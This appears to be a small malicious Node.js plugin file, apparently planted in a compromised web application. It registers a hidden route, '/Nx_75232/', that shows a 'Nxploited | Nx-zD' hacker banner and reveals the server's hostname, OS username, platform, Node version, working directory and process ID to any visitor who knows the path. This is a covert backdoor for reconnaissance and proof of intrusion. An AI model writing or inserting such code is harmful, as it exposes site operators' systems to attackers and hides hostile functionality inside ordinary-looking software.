'use strict';
var os=require('os');
exports.expressPreSession=function(h,ctx){var app=ctx.app;app.get('/Nx_75232/',function(q,r){var i={host:os.hostname(),user:os.userInfo().username,platform:os.platform(),node:process.version,cwd:process.cwd(),pid:process.pid};r.type('text/html').send('<html><body style="background:#111;color:#0f0;font:14px monospace;padding:20px"><h2 style="color:#f00;text-align:center">Nxploited | Nx-zD</h2><pre>'+JSON.stringify(i,null,2)+'</pre></body></html>')})};
